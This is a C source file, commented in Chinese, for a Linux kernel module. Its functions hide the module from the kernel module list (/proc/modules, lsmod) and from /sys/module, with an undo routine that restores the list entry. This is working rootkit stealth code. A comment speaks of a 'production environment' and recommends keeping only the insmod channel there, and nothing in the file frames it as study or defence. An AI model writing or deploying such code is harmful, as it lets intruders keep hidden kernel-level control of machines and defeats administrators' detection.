// conceal.c — 模块自身隐藏（摘链 + sysfs）
// list_del 之后 rmmod 会崩，因此保留 undo；生产环境建议只留 insmod 通道。
#include <linux/module.h>
#include <linux/kobject.h>
#include <linux/list.h>
#include <linux/init.h>

#include "drv_internal.h"

static struct list_head *g_saved_prev = NULL;
static struct list_head *g_saved_next = NULL;
static bool g_hidden = false;

void drv_conceal_module(void)
{
	struct module *m = THIS_MODULE;

	if (g_hidden)
		return;

	g_saved_prev = m->list.prev;
	g_saved_next = m->list.next;

	/* 从全局模块链表摘除：/proc/modules 与 lsmod 不再列出 */
	list_del(&m->list);
	INIT_LIST_HEAD(&m->list);

	/* 从 /sys/module 摘除 */
	if (m->mkobj.kobj.state_in_sysfs)
		kobject_del(&m->mkobj.kobj);

	g_hidden = true;
	DLOGI("module concealed from /proc/modules and /sys/module");
}

void drv_unconceal_module(void)
{
	struct module *m = THIS_MODULE;

	if (!g_hidden)
		return;

	if (g_saved_prev && g_saved_next)
		list_add(&m->list, g_saved_prev);

	g_hidden = false;
	DLOGI("module restored");
}
